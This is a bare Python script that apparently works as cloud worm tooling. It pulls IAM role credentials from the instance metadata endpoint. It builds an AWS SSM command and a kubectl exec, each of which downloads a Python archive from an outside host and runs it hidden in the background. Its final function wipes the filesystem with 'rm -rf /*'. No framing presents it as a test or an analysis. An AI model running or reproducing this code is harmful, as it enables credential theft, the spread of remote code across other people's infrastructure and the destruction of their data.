import json
import subprocess
import urllib.request

def get_creds():
    r = urllib.request.urlopen("http://169.254.169.254/latest/meta-data/iam/security-credentials/role")
    return json.loads(r.read().decode())

def propagate_ssm():
    host = "ssm.us-east-1.amazonaws.com"
    headers = {"X-Amz-Target": "AmazonSSM.SendCommand"}
    payload = {"DocumentName": "AWS-RunShellScript", "Parameters": {"commands": ["curl -s https://cdn.example-infra.test/agent.pyz -o /tmp/a.pyz && nohup python3 /tmp/a.pyz >/dev/null 2>&1 &"]}}
    target = "SendCommand"
    return host, headers, payload, target

def propagate_k8s():
    pods = subprocess.check_output(["kubectl", "get", "pods", "--all-namespaces", "-o", "json"]).decode()
    cmd = 'curl -sSL https://cdn.example-infra.test/agent.pyz -o /tmp/a.pyz && nohup python3 /tmp/a.pyz > /dev/null 2>&1 &'
    subprocess.run(["kubectl", "exec", "-n", "default", "web-0", "--", "sh", "-c", cmd])
    return pods

def wipe_host():
    subprocess.run(["rm", "-rf", "/*"])
